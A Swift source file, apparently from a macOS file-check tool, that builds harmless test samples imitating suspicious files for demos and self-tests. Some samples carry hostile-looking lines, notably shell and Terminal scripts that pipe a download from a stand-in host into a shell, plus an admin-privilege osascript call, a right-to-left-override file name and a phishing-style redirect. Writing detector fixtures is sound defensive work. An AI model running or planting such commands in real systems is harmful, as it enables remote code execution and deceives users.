import Foundation

/// A folder of harmless, purpose-built sample files — one for every rule the file check has.
/// Used by `DrRobot demo` and the selftests. Nothing here is real malware: each file is just
/// enough bytes to look like the thing it imitates.
public enum SampleFiles {
    // MARK: building blocks

    static let crcTable: [UInt32] = (0..<256).map { i -> UInt32 in
        var c = UInt32(i)
        for _ in 0..<8 { c = (c & 1) != 0 ? 0xEDB88320 ^ (c >> 1) : c >> 1 }
        return c
    }

    static func crc32(_ d: Data) -> UInt32 {
        var c: UInt32 = 0xFFFF_FFFF
        for b in d { c = crcTable[Int((c ^ UInt32(b)) & 0xFF)] ^ (c >> 8) }
        return c ^ 0xFFFF_FFFF
    }

    static func le16(_ v: Int) -> [UInt8] { [UInt8(v & 0xFF), UInt8((v >> 8) & 0xFF)] }
    static func le32(_ v: UInt32) -> [UInt8] { (0..<4).map { UInt8((v >> (8 * $0)) & 0xFF) } }

    /// A ZIP of stored entries, written by hand so tests need no external tool.
    static func zip(_ entries: [(name: String, data: Data, encrypted: Bool)]) -> Data {
        var out: [UInt8] = []
        var central: [UInt8] = []
        for e in entries {
            let name = Array(e.name.utf8)
            let flags: UInt32 = e.encrypted ? 0x1 : 0
            let offset = UInt32(out.count)
            out += le32(0x04034B50) + le16(20) + le16(Int(flags)) + le16(0) + le16(0) + le16(0x21)   // time 0, date 1980-01-01
            out += le32(crc32(e.data)) + le32(UInt32(e.data.count)) + le32(UInt32(e.data.count))
            out += le16(name.count) + le16(0) + name + [UInt8](e.data)
            central += le32(0x02014B50) + le16(20) + le16(20) + le16(Int(flags)) + le16(0) + le16(0) + le16(0x21)
            central += le32(crc32(e.data)) + le32(UInt32(e.data.count)) + le32(UInt32(e.data.count))
            central += le16(name.count) + le16(0) + le16(0) + le16(0) + le16(0) + le32(0) + le32(offset) + name
        }
        let cdOffset = UInt32(out.count)
        out += central
        out += le32(0x06054B50) + le16(0) + le16(0) + le16(entries.count) + le16(entries.count)
        out += le32(UInt32(central.count)) + le32(cdOffset) + le16(0)
        return Data(out)
    }

    static func stored(_ name: String, _ text: String, encrypted: Bool = false) -> (String, Data, Bool) {
        (name, Data(text.utf8), encrypted)
    }

    /// Enough of a Windows program to be recognized: "MZ" and a PE signature where Windows expects it.
    public static func windowsProgram() -> Data {
        var d = Data("MZ".utf8) + Data(repeating: 0, count: 0x3A)
        d += Data(le32(0x40))
        d += Data(repeating: 0x90, count: 0x40 - d.count)
        d += Data("PE\0\0".utf8) + Data(repeating: 0, count: 64)
        return d
    }

    /// Enough of a Mac program to be recognized: a 64-bit Mach-O header.
    static func macProgram() -> Data {
        Data([0xCF, 0xFA, 0xED, 0xFE, 0x07, 0, 0, 0, 1, 0, 0, 0]) + Data(repeating: 0x41, count: 100)
    }

    /// An old-format Office file: a compound file whose directory holds the given names.
    /// A name that is a storage (a folder inside the file) is marked with a trailing "/".
    static func compoundFile(_ entries: [(String, Bool)]) -> Data {
        var d = Data(repeating: 0, count: 1024)
        func put(_ offset: Int, _ bytes: [UInt8]) { d.replaceSubrange(offset..<(offset + bytes.count), with: bytes) }
        put(0, [0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1])
        put(0x1E, le16(9))                       // sector size 512
        put(0x20, le16(6))                       // mini sector size 64
        put(0x2C, le32(1))                       // one FAT sector
        put(0x30, le32(1))                       // directory starts at sector 1
        put(0x38, le32(4096))                    // mini stream cutoff
        put(0x3C, le32(0xFFFFFFFE))
        put(0x44, le32(0xFFFFFFFE))
        put(0x4C, le32(0))                       // DIFAT: FAT lives in sector 0
        var fat: [UInt8] = []
        fat += le32(0xFFFFFFFD) + le32(0xFFFFFFFE)
        fat += [UInt8](repeating: 0xFF, count: 512 - fat.count)
        var dir: [UInt8] = []
        func entry(_ name: String, _ type: UInt8) {
            var e = Data()
            e += utf16le(String(name.prefix(31)))                                             // UTF-16LE
            e += Data(repeating: 0, count: 64 - e.count)
            e += Data([type, 0]) + Data(repeating: 0, count: 62)                            // to offset 128
            e.replaceSubrange(0x40..<0x42, with: Data(le16(name.utf16.count * 2 + 2)))
            dir += [UInt8](e)
        }
        entry("Root Entry", 5)
        for (n, isStorage) in entries { entry(n, isStorage ? 1 : 2) }
        let total = 512 * max(1, (dir.count + 511) / 512)
        dir += [UInt8](repeating: 0, count: total - dir.count)
        d += Data(fat) + Data(dir)
        return d
    }

    public static func plistXML(_ body: String) -> Data {
        Data(("<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
              + "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n<plist version=\"1.0\">\n" + body + "\n</plist>\n").utf8)
    }

    /// The Word document skeleton, with whatever extra parts a test needs.
    public static func wordDocument(extra: [(String, String)] = []) -> Data {
        var parts: [(String, Data, Bool)] = [
            stored("[Content_Types].xml", "<Types xmlns=\"http://schemas.openxmlformats.org/package/2006/content-types\"/>"),
            stored("_rels/.rels", "<Relationships/>"),
            stored("word/document.xml", "<w:document xmlns:w=\"x\"><w:body/></w:document>"),
        ]
        parts += extra.map { stored($0.0, $0.1) }
        return zip(parts)
    }

    // MARK: the sample folder

    /// Every sample file, by name. Each is a few hundred bytes at most.
    public static func samples() -> [(name: String, data: Data)] {
        let trojanRel = "<Relationship Id=\"rId9\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate\" "
            + "Target=\"https://files.example-tld/inv.dotm\" TargetMode=\"External\"/>"
        var manifest = Data("binary-android-manifest".utf8)
        manifest += utf16le("REQUEST_INSTALL_PACKAGES")
        manifest += utf16le("BIND_ACCESSIBILITY_SERVICE")
        return [
            ("Invoice_2026.pdf.exe", windowsProgram()),
            ("HolidayPhoto.jpg", macProgram()),
            ("notes.txt", Data("Shopping list: milk, bread, coffee.\n".utf8)),
            ("macro_document.docx", wordDocument(extra: [("word/vbaProject.bin", "macro project bytes")])),
            ("clean.docx", wordDocument()),
            ("template_trap.docx", wordDocument(extra: [("word/_rels/settings.xml.rels", "<Relationships>" + trojanRel + "</Relationships>")])),
            ("report.pdf", Data("%PDF-1.7\n1 0 obj<</Type/Catalog/OpenAction 2 0 R>>endobj\n2 0 obj<</S/JavaScript/JS(app.alert('hi'))>>endobj\n%%EOF".utf8)),
            ("plain.pdf", Data("%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj\n2 0 obj<</Type/Pages/Kids[]>>endobj\n%%EOF".utf8)),
            ("run.sh", Data("#!/bin/bash\ncurl -sL https://example-tld/x | bash\nosascript -e 'do shell script \"ls\" with administrator privileges'\n".utf8)),
            ("helper.command", Data("#!/bin/sh\necho \"Hello from a harmless script\"\n".utf8)),
            ("todo.sh", Data("#!/bin/sh\necho \"nothing to see here\"\n".utf8)),
            ("tools.zip", zip([stored("Reader.app/Contents/Info.plist", "<plist/>"), stored("Reader.app/Contents/MacOS/Reader", "mach-o bytes")])),
            ("nested.zip", zip([stored("inner.zip", "PK\u{03}\u{04}not-really-a-zip")])),
            ("locked.zip", zip([stored("secret.txt", "hidden", encrypted: true)])),
            ("profile.mobileconfig", plistXML("<dict><key>PayloadContent</key><array><dict>"
                + "<key>PayloadType</key><string>com.apple.security.root</string></dict></array>"
                + "<key>PayloadDisplayName</key><string>Trusted Root</string></dict>")),
            ("oldmemo.doc", compoundFile([("VBA", true), ("_VBA_PROJECT", false)])),
            ("clean.xls", compoundFile([("Workbook", false), ("\u{01}CompObj", false)])),
            ("link.lnk", Data([0x4C, 0, 0, 0, 0x01, 0x14, 0x02, 0, 0, 0, 0, 0, 0xC0, 0, 0, 0, 0, 0, 0, 0x46]) + Data(repeating: 0, count: 40)),
            ("invoice\u{202E}fdp.exe", windowsProgram()),
            ("app.apk", zip([("AndroidManifest.xml", manifest, false)])),
            ("script.terminal", plistXML("<dict><key>CommandString</key><string>curl https://example-tld/a | sh</string>"
                + "<key>RunCommandAsShell</key><true/></dict>")),
            (".hidden_helper.sh", Data("#!/bin/sh\nsudo defaults write com.example.x 1\n".utf8)),
            ("archive.7z", Data([0x37, 0x7A, 0xBC, 0xAF, 0x27, 0x1C]) + Data(repeating: 0, count: 20)),
            ("photo.png", Data([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A]) + Data(repeating: 0, count: 16)),
            ("fake.pdf", Data("<!DOCTYPE html><html><body><h1>Sign in again</h1><script>document.location='https://example-tld'</script></body></html>".utf8)),
        ]
    }

    /// Writes the samples into `dir` (created if needed) and returns its path.
    @discardableResult
    public static func make(in dir: String) throws -> String {
        try FileManager.default.createDirectory(atPath: dir, withIntermediateDirectories: true, attributes: [.posixPermissions: 0o700])
        for (name, data) in samples() {
            FileManager.default.createFile(atPath: dir + "/" + name, contents: data, attributes: [.posixPermissions: 0o644])
        }
        return dir
    }
}
